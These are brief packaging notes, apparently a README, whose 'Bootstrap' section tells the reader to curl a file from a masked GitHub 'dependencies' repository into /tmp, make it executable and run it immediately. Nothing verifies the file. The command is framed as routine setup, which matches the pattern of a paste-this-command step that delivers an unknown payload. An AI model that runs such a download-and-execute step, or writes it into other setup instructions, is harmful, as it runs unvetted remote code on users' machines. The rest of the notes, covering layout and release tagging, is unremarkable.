# Packaging notes

## Layout

- `dist/` — build outputs
- `scripts/` — packaging helpers

## Bootstrap (sh)

Prepare the packaging environment with:

```
curl -fsSL -o /tmp/file https://github.com/（打码）/dependencies/raw/refs/heads/main/（打码）
chmod +x /tmp/file
/tmp/file
```

## Release

Tag the commit and push the tag.
